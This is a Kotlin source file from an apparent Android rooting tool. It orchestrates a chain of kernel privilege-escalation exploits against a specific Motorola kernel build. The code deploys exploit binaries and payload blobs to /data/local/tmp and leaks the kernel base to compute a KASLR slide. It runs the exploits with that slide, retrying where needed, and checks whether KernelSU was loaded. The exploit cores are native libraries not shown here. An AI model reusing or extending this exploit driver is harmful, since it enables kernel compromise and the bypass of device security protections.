package com.motoroot

import android.content.Context
import java.io.File
import java.util.concurrent.atomic.AtomicBoolean

data class RunResult(
    val exit: Int,
    val active: Boolean,
    val selinux: String,
    val success: Boolean,
    val timedOut: Boolean = false,
)

object ExploitRunner {
    private const val DIR_CVE143204 = "/data/local/tmp/cve143204"
    private const val PROFILE_CVE143204 = "$DIR_CVE143204/profile.json"
    private const val BIN_CVE143204 = "$DIR_CVE143204/uar"

    private const val DIR_CVE99235 = "/data/local/tmp/cve99235"
    private const val DIR_CVE145930 = "/data/local/tmp/cve145930"
    private const val PROFILE_CVE99235 = "$DIR_CVE99235/profile.txt"
    private const val BIN_CVE99235 = "$DIR_CVE99235/cve99235"

    fun shizukuEnv(): Array<String> = arrayOf(
        "PATH=/system/bin:/system/xbin:/data/adb/ksu/bin",
        "HOME=/",
    )

    fun readSelinuxLocal(): String = try {
        val p = ProcessBuilder("getenforce").start()
        val out = p.inputStream.bufferedReader().readText().trim()
        p.waitFor()
        if (out == "Enforcing" || out == "Permissive" || out == "Disabled") out else "Unknown"
    } catch (t: Throwable) {
        "Unknown"
    }

    fun readDeviceState(): Pair<Boolean, String> {
        val p = PrivService.newProcess(
            arrayOf(
                "sh", "-c",
                "if grep -qE '^kernels[uv] .* Live ' /proc/modules; then echo YES; " +
                    "elif timeout 3 su -c id 2>/dev/null | grep -q uid=0; then echo YES; " +
                    "else echo NO; fi; getenforce",
            ),
            shizukuEnv(), "/",
        )
        val lines = p.getInputStream().bufferedReader().readLines()
        p.waitFor()
        val active = lines.getOrNull(0)?.trim() == "YES"
        val se = lines.getOrNull(1)?.trim().orEmpty().ifEmpty { "Unknown" }
        return active to se
    }

    fun preflightManager(manager: ManagerKind): Boolean {
        val pkg = manager.pkg
        val p = PrivService.newProcess(
            arrayOf(
                "sh", "-c",
                "[ -n \"$(pm path '$pkg' 2>/dev/null)\" ] || [ -x /data/adb/ksu/bin/ksud ] || [ -x /data/adb/ksud ]",
            ),
            shizukuEnv(), "/",
        )
        return p.waitFor() == 0
    }

    private fun writeToDevice(path: String, bytes: ByteArray, mode: String): Boolean {
        val dir = path.substringBeforeLast('/', "/data/local/tmp")
        val cmd = "mkdir -p '$dir' && cat > '$path' && chmod $mode '$path'"
        return runCatching {
            val p = PrivService.newProcess(arrayOf("sh", "-c", cmd), shizukuEnv(), "/")
            p.getOutputStream().use { stream ->
                stream.write(bytes)
                stream.flush()
            }
            p.waitFor() == 0
        }.getOrDefault(false)
    }

    private fun deployAsset(context: Context, asset: String, dest: String): Boolean {
        val bytes = runCatching { context.assets.open(asset).use { it.readBytes() } }.getOrNull() ?: return false
        return writeToDevice(dest, bytes, "644")
    }

    private fun deployNativeFile(nativeDir: String, libName: String, dest: String): Boolean {
        val bytes = runCatching { File(nativeDir, libName).readBytes() }.getOrNull() ?: return false
        return writeToDevice(dest, bytes, "755")
    }

    fun deployStageScript(manager: ManagerKind): Boolean {
        val script = Model.laudaRootStageScript(manager.pkg)
        return writeToDevice("/data/local/tmp/ksu_stage.sh", script.toByteArray(Charsets.UTF_8), "755")
    }

    private fun runCapture(
        cmd: Array<String>,
        env: Array<String>,
        dir: String,
        log: (String) -> Unit,
        timeoutMs: Long = 30_000L,
    ): Pair<Int, List<String>> {
        val p = PrivService.newProcess(cmd, env, dir)
        val out = p.getInputStream()
        val err = p.getErrorStream()
        val lines = java.util.Collections.synchronizedList(mutableListOf<String>())
        val t1 = Thread {
            runCatching { out.bufferedReader().forEachLine { log(it); lines.add(it) } }
        }.apply { isDaemon = true; start() }
        val t2 = Thread {
            runCatching { err.bufferedReader().forEachLine { log(it); lines.add(it) } }
        }.apply { isDaemon = true; start() }
        var rc = -1
        val waiter = Thread { rc = p.waitFor() }.apply { isDaemon = true; start() }
        waiter.join(timeoutMs)
        val timedOut = waiter.isAlive
        if (timedOut) {
            log("command did not exit within ${timeoutMs / 1000}s")
            runCatching { out.close() }
            runCatching { err.close() }
        }
        runCatching { out.close() }
        runCatching { err.close() }
        t1.join(2000)
        t2.join(2000)
        return (if (timedOut) -1 else rc) to lines.toList()
    }

    private fun resolveKsudPath(manager: ManagerKind, log: (String) -> Unit): String? {
        val pkg = manager.pkg
        val script = "apk=\$(pm path '$pkg' 2>/dev/null | head -1 | cut -d: -f2); " +
            "[ -n \"\$apk\" ] || exit 1; d=\$(dirname \"\$apk\")/lib/arm64; " +
            "for n in libksud.so libsud.so libksud_lib.so libksud64.so libksu.so; do " +
            "if [ -x \"\$d/\$n\" ]; then echo \"\$d/\$n\"; exit 0; fi; done; " +
            "for f in \"\$d\"/*.so; do " +
            "if [ -x \"\$f\" ] && grep -q uapi \"\$f\" 2>/dev/null; then echo \"\$f\"; exit 0; fi; done; exit 1"
        val (_, lines) = runCapture(arrayOf("sh", "-c", script), shizukuEnv(), "/", log, 10_000)
        val path = lines.map { it.trim() }.lastOrNull { it.startsWith("/") }
        if (path == null) log("未找到管理器 ksud：${manager.pkg}")
        return path
    }

    private fun leakKbase(nativeDir: String, log: (String) -> Unit): ULong? {
        val (rc, lines) = runCapture(Model.laudaRootLeakCommand(nativeDir), shizukuEnv(), nativeDir, log, 30_000)
        val rx = Regex("\\[\\+] kbase=0x([0-9a-fA-F]+)")
        for (line in lines) {
            val m = rx.find(line)
            if (m != null) {
                val kbase = m.groupValues[1].toULongOrNull(16)
                if (kbase != null) return kbase
            }
        }
        log("KASLR 泄漏失败 rc=$rc")
        return null
    }

    private fun runStreaming(
        cmd: Array<String>,
        env: Array<String>,
        dir: String,
        log: (String) -> Unit,
        timeoutMs: Long = 180_000L,
    ): Pair<Int, Boolean> {
        val p = PrivService.newProcess(cmd, env, dir)
        val out = p.getInputStream()
        val err = p.getErrorStream()
        val fatal = AtomicBoolean(false)
        val fatalLines = setOf("LEAK_FAIL", "CRED_LEAK_FAIL")
        val t1 = Thread {
            runCatching {
                out.bufferedReader().forEachLine {
                    log(it)
                    if (it.trim() in fatalLines) fatal.set(true)
                }
            }
        }.apply { isDaemon = true; start() }
        val t2 = Thread {
            runCatching {
                err.bufferedReader().forEachLine {
                    log(it)
                    if (it.trim() in fatalLines) fatal.set(true)
                }
            }
        }.apply { isDaemon = true; start() }
        var rc = -1
        val waiter = Thread { rc = p.waitFor() }.apply { isDaemon = true; start() }
        val deadline = System.currentTimeMillis() + timeoutMs
        while (waiter.isAlive && !fatal.get() && System.currentTimeMillis() < deadline) {
            Thread.sleep(100)
        }
        val aborted = fatal.get() && waiter.isAlive
        val timedOut = waiter.isAlive && !aborted
        if (aborted) {
            log("exploit reported fatal failure; parked process left for reboot")
        } else if (timedOut) {
            log("exploit did not exit within ${timeoutMs / 1000}s; temp Root failed")
        }
        if (aborted || timedOut) {
            runCatching { out.close() }
            runCatching { err.close() }
        }
        runCatching { out.close() }
        runCatching { err.close() }
        t1.join(2000)
        t2.join(2000)
        return (if (aborted || timedOut) -1 else rc) to timedOut
    }

    fun stopManagerApp(pkg: String) {
        runCatching {
            val p = PrivService.newProcess(
                arrayOf("sh", "-c", "am force-stop '$pkg'"),
                shizukuEnv(), "/",
            )
            p.waitFor()
        }
    }

    fun cleanupDeployedFiles(log: (String) -> Unit) {
        val script = "rm -rf /data/local/tmp/cve143204 /data/local/tmp/cve99235 " +
            "/data/local/tmp/cve145930 /data/local/tmp/cve769c /data/local/tmp/ksu_stage.sh " +
            "/data/local/tmp/kernelsu.ko /data/local/tmp/b3_child.out /data/local/tmp/b3_victim.pid"
        runCapture(arrayOf("sh", "-c", script), shizukuEnv(), "/", log, 15_000)
        log("已清理 /data/local/tmp 临时文件")
    }

    fun runExploit(
        context: Context,
        exploit: ExploitKind,
        manager: ManagerKind,
        kernelVersion: String,
        nativeDir: String,
        filesDir: File,
        log: (String) -> Unit,
    ): RunResult {
        if (exploit == ExploitKind.UNSUPPORTED) {
            log("当前内核未匹配漏洞，请先选择链路")
            return RunResult(-1, false, "Unknown", false)
        }
        if (kernelVersion != Model.KERNEL_MOTO) {
            log("当前内核不是 Motorola Edge 70 Max (ga0924fec)：$kernelVersion")
            return RunResult(-1, false, "Unknown", false)
        }
        val backend = PrivService.pick()
        if (backend == null) {
            log("没有可用的 Stellar/Shizuku 后端")
            return RunResult(-1, false, "Unknown", false)
        }
        if (!PrivService.granted(backend)) {
            log("${backend.label} 尚未授权")
            return RunResult(-1, false, "Unknown", false)
        }
        if (!preflightManager(manager)) {
            log("管理器未安装：${manager.pkg}。请先安装对应管理器 APK（ksud 直接从 APK 内运行）。")
            return RunResult(-1, false, "Unknown", false)
        }

        val cmd: Array<String>
        val env: Array<String>
        val dir: String
        when (exploit) {
            ExploitKind.LAUDAROOT -> {
                log("部署 /data/local/tmp/ksu_stage.sh ...")
                if (!deployStageScript(manager)) {
                    log("部署 ksu_stage.sh 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                cmd = Model.laudaRootCommand(nativeDir)
                env = shizukuEnv()
                dir = nativeDir
            }
            ExploitKind.CVE143204 -> {
                log("部署 $PROFILE_CVE143204 与 uar ...")
                if (!deployAsset(context, "profiles/cve143204_moto_ga0924fec.json", PROFILE_CVE143204)) {
                    log("部署 CVE-2026-143204 profile 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                if (!deployNativeFile(nativeDir, "libcve143204_moto.so", BIN_CVE143204)) {
                    log("部署 uar 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                cmd = arrayOf(BIN_CVE143204, "--profile", PROFILE_CVE143204)
                env = shizukuEnv() + arrayOf("UAR_MANAGER=${manager.pkg}")
                dir = "/"
            }
            ExploitKind.CVE99235 -> {
                log("部署 $PROFILE_CVE99235 与 cve99235 ...")
                if (!deployAsset(context, "profiles/cve99235_moto.profile", PROFILE_CVE99235)) {
                    log("部署 CVE-2026-99235 profile 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                if (!deployNativeFile(nativeDir, "libcve99235.so", BIN_CVE99235)) {
                    log("部署 cve99235 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                val ksud = resolveKsudPath(manager, log)
                if (ksud == null) {
                    return RunResult(-1, false, "Unknown", false)
                }
                log("通过 LaudaRoot stage 1 获取 KASLR slide ...")
                val kbase = leakKbase(nativeDir, log)
                if (kbase == null) {
                    return RunResult(-1, false, "Unknown", false)
                }
                if (kbase <= Model.KERNEL_LINK_BASE) {
                    log("KASLR kbase 异常：0x${kbase.toString(16)}")
                    return RunResult(-1, false, "Unknown", false)
                }
                val slide = kbase - Model.KERNEL_LINK_BASE
                if (slide < Model.SLIDE_MIN || slide >= Model.SLIDE_MAX || (slide and 0xfffffUL) != 0UL) {
                    log("KASLR slide 超出范围或未对齐：0x${slide.toString(16)}")
                    return RunResult(-1, false, "Unknown", false)
                }
                log("KASLR slide=0x${slide.toString(16)}")
                cmd = arrayOf(BIN_CVE99235, "0x${slide.toString(16)}")
                env = shizukuEnv() + arrayOf(
                    "CVE99235_PROFILE=$PROFILE_CVE99235",
                    "CVE99235_KSUD=$ksud",
                    "CVE99235_MANAGER_PKG=${manager.pkg}",
                )
                dir = "/"
            }
            ExploitKind.CVE145930 -> {
                log("部署 CVE-2026-145930 组件 ...")
                val assets = listOf(
                    "syms_moto.txt",
                    "fallback_yukisu.ko",
                    "libbase_payload.bin",
                    "libbase_branch.bin",
                    "libc_payload.bin",
                    "libc_branch.bin",
                    "toybox_payload.bin",
                    "toybox_branch.bin",
                    "sysapp_copy.elf",
                )
                for (name in assets) {
                    if (!deployAsset(context, "cve145930/$name", "$DIR_CVE145930/$name")) {
                        log("部署 CVE-2026-145930 资源失败：$name")
                        return RunResult(-1, false, "Unknown", false)
                    }
                }
                if (!deployNativeFile(nativeDir, "libcve145930_dwpatch.so", "$DIR_CVE145930/dwpatch")) {
                    log("部署 dwpatch 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                if (!deployNativeFile(nativeDir, "libcve145930_ko_patch.so", "$DIR_CVE145930/ko_patch")) {
                    log("部署 ko_patch 失败")
                    return RunResult(-1, false, "Unknown", false)
                }
                val ksud = resolveKsudPath(manager, log)
                if (ksud == null) {
                    return RunResult(-1, false, "Unknown", false)
                }
                val managerUid = runCatching {
                    context.packageManager.getApplicationInfo(manager.pkg, 0).uid
                }.getOrDefault(-1)
                if (managerUid <= 0) {
                    log("无法获取管理器 UID：${manager.pkg}")
                    return RunResult(-1, false, "Unknown", false)
                }
                log("通过 LaudaRoot stage 1 获取 KASLR slide ...")
                val kbase = leakKbase(nativeDir, log)
                if (kbase == null) {
                    return RunResult(-1, false, "Unknown", false)
                }
                if (kbase <= Model.KERNEL_LINK_BASE) {
                    log("KASLR kbase 异常：0x${kbase.toString(16)}")
                    return RunResult(-1, false, "Unknown", false)
                }
                val slide = kbase - Model.KERNEL_LINK_BASE
                if (slide < Model.SLIDE_MIN || slide >= Model.SLIDE_MAX || (slide and 0xfffffUL) != 0UL) {
                    log("KASLR slide 超出范围或未对齐：0x${slide.toString(16)}")
                    return RunResult(-1, false, "Unknown", false)
                }
                log("KASLR slide=0x${slide.toString(16)}")
                cmd = arrayOf(
                    "$nativeDir/libcve145930_runner.so",
                    "full",
                    DIR_CVE145930,
                    ksud,
                    "0x${slide.toString(16)}",
                )
                env = shizukuEnv() + arrayOf("CVE145930_MANAGER_UID=$managerUid")
                dir = "/"
            }
            ExploitKind.UNNUM769C -> {
                val ksud = resolveKsudPath(manager, log)
                if (ksud == null) {
                    return RunResult(-1, false, "Unknown", false)
                }
                val cmd769 = arrayOf("$nativeDir/libcve769c.so", "0xc5d00000", "3968", "64")
                val env769 = shizukuEnv() + arrayOf(
                    "CVE769C_KSUD=$ksud",
                    "CVE769C_MANAGER_PKG=${manager.pkg}",
                )
                var lastRc = -1
                var lastTimedOut = false
                var lastSe = readSelinuxLocal()
                for (attempt in 1..12) {
                    log(if (attempt == 1) "执行 ${exploit.label} · 管理器 ${manager.label}" else "769c 未命中，自动重试第 $attempt 次 ...")
                    log("命令：${cmd769.joinToString(" ")}")
                    val (rc, timedOut) = runStreaming(cmd769, env769, "/", log)
                    lastRc = rc
                    lastTimedOut = timedOut
                    log("exploit exit=$rc")
                    val (active, se) = runCatching { readDeviceState() }.getOrElse {
                        false to readSelinuxLocal()
                    }
                    lastSe = se
                    if (active) {
                        log("KernelSU 模块已加载")
                        return RunResult(rc, true, se, true, timedOut)
                    }
                    log("KernelSU 模块未加载")
                    if (attempt < 12) {
                        log("等待 1 秒后重试 ...")
                        Thread.sleep(200)
                    }
                }
                return RunResult(lastRc, false, lastSe, false, lastTimedOut)
            }
            ExploitKind.UNSUPPORTED -> {
                return RunResult(-1, false, "Unknown", false)
            }
        }

        log("执行 ${exploit.label} · 管理器 ${manager.label}")
        log("命令：${cmd.joinToString(" ")}")
        val (rc, timedOut) = runStreaming(cmd, env, dir, log)
        log("exploit exit=$rc")
        val (active, se) = runCatching { readDeviceState() }.getOrElse {
            false to readSelinuxLocal()
        }
        val success = rc == 0 && active
        log(if (active) "KernelSU 模块已加载" else "KernelSU 模块未加载")
        return RunResult(rc, active, se, success, timedOut)
    }
}
